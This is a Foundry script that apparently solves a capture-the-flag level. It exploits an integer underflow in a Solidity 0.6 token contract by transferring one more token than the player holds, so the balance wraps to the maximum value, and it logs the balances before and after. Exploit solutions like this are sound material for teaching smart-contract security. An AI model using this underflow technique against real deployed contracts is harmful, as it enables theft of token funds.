// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

// TODO: Define the target contract interface
interface ITarget {
    function balanceOf(address _owner) external view returns (uint256);
    function transfer(address _to, uint256 _value) external returns (bool);
}

contract LevelScript is BaseLevelScript {
    function run() external {
        setUpBase();

        ITarget target = ITarget(INSTANCE);

        uint256 initialBalance = target.balanceOf(PLAYER);
        console2.log("Initial balance:", initialBalance);

        // Exploit: Transfer more than we have to cause underflow
        // In Solidity 0.6 (no overflow protection), this will underflow:
        // balances[msg.sender] = initialBalance - (initialBalance + 1)
        // This underflows to type(uint256).max
        uint256 transferAmount = initialBalance + 1;

        console2.log("Transferring:", transferAmount);
        target.transfer(address(0xdead), transferAmount);

        uint256 finalBalance = target.balanceOf(PLAYER);
        console2.log("Final balance (after underflow):", finalBalance);

        tearDownBase();
    }
}